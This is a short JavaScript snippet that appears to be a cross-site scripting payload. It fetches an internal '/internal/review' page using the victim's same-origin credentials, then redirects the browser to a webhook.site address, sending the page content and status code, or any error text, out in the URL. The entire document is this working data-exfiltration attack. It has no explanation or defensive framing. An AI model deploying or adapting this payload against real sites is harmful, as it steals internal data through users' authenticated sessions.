(async () => {
  const S = 'https://webhook.site/85305423-2a01-4355-8c7b-cad47eebc6cb';
  const go = (u) => { try { location.href = u; } catch (e) {} };
  try {
    const r = await fetch('/internal/review', { credentials: 'same-origin' });
    const t = await r.text();
    go(S + '/?xd=' + encodeURIComponent(t.slice(0, 1500)) + '&st=' + r.status);
  } catch (e) {
    go(S + '/?xerr=' + encodeURIComponent(String(e)));
  }
})();
